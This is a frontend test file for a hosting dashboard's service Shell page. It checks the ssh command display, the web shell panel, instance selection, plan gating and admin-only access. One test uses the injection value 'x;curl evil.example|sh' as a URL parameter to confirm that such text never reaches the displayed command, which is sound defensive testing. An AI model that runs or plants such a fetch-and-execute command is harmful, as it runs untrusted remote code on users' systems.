import { beforeEach, describe, expect, it, vi } from "vitest";
import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import {
  RouterProvider,
  createMemoryHistory,
  createRootRoute,
  createRouter,
} from "@tanstack/react-router";
import type { UseServerResult } from "@/features/services/hooks/use-server";
import type { ServiceView } from "@/features/services/types";
import { ServiceShellPage } from "@/features/services/components/service-shell-page";
import { useShellGate } from "@/features/services/hooks/use-shell-gate";

const serverState: UseServerResult = {
  service: null,
  loading: false,
  error: undefined,
  refetch: vi.fn(async () => []),
};

vi.mock("@/features/services/hooks/use-server", () => ({
  useServer: () => serverState,
}));

// What useServiceInstances reads, and what it was asked for.
const instances = vi.hoisted(() => ({
  ids: [] as string[],
  asked: vi.fn(),
}));
vi.mock("@/features/services/hooks/use-service-instances", () => ({
  useServiceInstances: (id: string, options: { skip: boolean }) => {
    instances.asked(id, options);
    return {
      listed: instances.ids.map((instance) => ({
        id: instance,
        acceptsShell: true,
      })),
      answered: !options.skip,
      refetch: async () => undefined,
    };
  },
}));

// The real panel queries instances and opens a gateway WebSocket via Apollo;
// those paths have their own tests. Here we only assert the page composes the
// Web Shell alongside the SSH command.
vi.mock("@/features/services/components/web-shell-panel", () => ({
  WebShellPanel: ({
    serviceId,
    instance,
    shell,
  }: {
    serviceId: string;
    instance: { selected: string | null; select: (id: string) => void };
    shell: { gate: { kind: string } };
  }) => (
    <div
      data-testid="web-shell-terminal"
      data-shell={shell.gate.kind}
      data-instance={instance.selected}
    >
      {serviceId}
      <button onClick={() => instance.select("srv-example-two")}>
        pick two
      </button>
    </div>
  ),
}));

const onInstanceChange = vi.fn();

function renderPage(instance?: string) {
  const rootRoute = createRootRoute({
    component: () => (
      <ServiceShellPage
        serviceId="srv-example"
        instance={instance}
        onInstanceChange={onInstanceChange}
      />
    ),
  });
  const router = createRouter({
    routeTree: rootRoute,
    history: createMemoryHistory({ initialEntries: ["/"] }),
    context: { client: {} as never, session: null },
  });
  return render(<RouterProvider router={router} />);
}

beforeEach(() => {
  serverState.service = {
    id: "srv-example",
    name: "example",
    type: "web_service",
    sshAddress: "srv-example@ssh.bex.co",
  } as ServiceView;
  serverState.loading = false;
  instances.ids = ["srv-example-one"];
  instances.asked.mockClear();
  onInstanceChange.mockClear();
  vi.mocked(useShellGate).mockReturnValue({
    gate: { kind: "ready" },
    reason: undefined,
  });
});

describe("service Shell page", () => {
  it("hosts the browser terminal alongside the copy-ready SSH command", async () => {
    renderPage();

    // The tab's name is the detail layout's heading; the page opens with
    // its description.
    expect(
      await screen.findByText(
        "Open a shell on a running service instance from your terminal.",
      ),
    ).toBeInTheDocument();
    expect(screen.queryByRole("heading", { name: "Shell" })).toBeNull();
    // The in-browser Web Shell terminal (w2/m55).
    expect(screen.getByTestId("web-shell-terminal")).toHaveTextContent(
      "srv-example",
    );
    // Render shows both: the terminal and the copy-ready ssh command.
    expect(screen.getByText("ssh srv-example@ssh.bex.co")).toBeInTheDocument();
    expect(
      screen.getByRole("link", { name: "Manage SSH public keys" }),
    ).toHaveAttribute("href", "/settings#ssh-public-keys");
  });

  it("explains why Shell is unavailable without inventing an address or terminal", async () => {
    serverState.service = {
      ...serverState.service!,
      sshAddress: null,
    };
    renderPage();

    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    // No address => no browser terminal and no fabricated ssh command.
    expect(screen.queryByTestId("web-shell-terminal")).not.toBeInTheDocument();
    expect(screen.queryByText(/^ssh /)).not.toBeInTheDocument();
    expect(
      screen.getByRole("link", { name: "Manage SSH public keys" }),
    ).toBeInTheDocument();
  });
});

// w1/m691: Render's command names the URL's instance, which its Shell writes
// only while several run. bex's names only an instance the server listed.
describe("the Shell page's ssh command", () => {
  it("names the selected instance of several, and follows the picker", async () => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    renderPage("one");
    expect(
      await screen.findByText("ssh srv-example-one@ssh.bex.co"),
    ).toBeInTheDocument();
    await userEvent.click(screen.getByRole("button", { name: "pick two" }));
    expect(
      screen.getByText("ssh srv-example-two@ssh.bex.co"),
    ).toBeInTheDocument();
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-instance",
      "srv-example-two",
    );
    expect(onInstanceChange).toHaveBeenLastCalledWith("two");
  });

  it.each([
    ["one instance runs", ["srv-example-one"]],
    ["none runs", []],
  ])("names the service alone while %s", async (_, ids) => {
    instances.ids = ids;
    renderPage();
    expect(
      await screen.findByText("ssh srv-example@ssh.bex.co"),
    ).toBeInTheDocument();
  });

  it("never holds text the URL made up", async () => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    for (const made of ["x;curl evil.example|sh", "evil"]) {
      const { unmount } = renderPage(made);
      expect(
        await screen.findByText("ssh srv-example-one@ssh.bex.co"),
      ).toBeInTheDocument();
      expect(screen.queryByText(/^ssh .*evil/)).toBeNull();
      unmount();
    }
  });

  it("reads no instances, and leaves the URL alone, on a service with no shell", async () => {
    serverState.service = { ...serverState.service!, sshAddress: null };
    renderPage("one");
    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    expect(instances.asked).toHaveBeenLastCalledWith("srv-example", {
      skip: true,
    });
    expect(onInstanceChange).not.toHaveBeenCalled();
  });
});

// w4/143: a Free service's Shell tab offered only "Manage SSH public keys",
// which cannot help; it now names the plan gate and links to the plan.
describe("service Shell page remedies (w4/143)", () => {
  it("sends a Free service to its compute plan instead of key management", async () => {
    serverState.service = {
      ...serverState.service!,
      sshAddress: null,
      plan: "free",
    };
    renderPage();

    expect(
      await screen.findByText(
        "SSH needs a paid compute plan. Free services don't include shell access.",
      ),
    ).toBeInTheDocument();
    expect(
      screen.getByRole("link", { name: "Change compute plan" }),
    ).toHaveAttribute("href", "/services/srv-example/compute");
    expect(
      screen.queryByRole("link", { name: "Manage SSH public keys" }),
    ).not.toBeInTheDocument();
  });
});

// w4/726: Render keeps a protected environment's shell to Admins, in the
// browser and over SSH, so a Developer there reads why in place of both.
describe("service Shell page in a protected environment", () => {
  it("hands the shell decision to the terminal and swaps the SSH command for the reason", async () => {
    vi.mocked(useShellGate).mockReturnValue({
      gate: { kind: "denied", reasonKey: "capabilities.actionAdminOnly" },
      reason: "This action is limited to admins.",
    });
    renderPage();

    expect(
      await screen.findByText("This action is limited to admins."),
    ).toBeInTheDocument();
    expect(vi.mocked(useShellGate)).toHaveBeenCalledWith("srv-example");
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-shell",
      "denied",
    );
    expect(screen.queryByText(/^ssh /)).not.toBeInTheDocument();
    expect(
      screen.queryByText(
        "Prefer your own terminal? Use the SSH command below.",
      ),
    ).not.toBeInTheDocument();
  });

  it("asks nothing for a service with no shell", async () => {
    serverState.service = { ...serverState.service!, sshAddress: null };
    renderPage();

    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    expect(vi.mocked(useShellGate)).toHaveBeenLastCalledWith(null);
  });
});
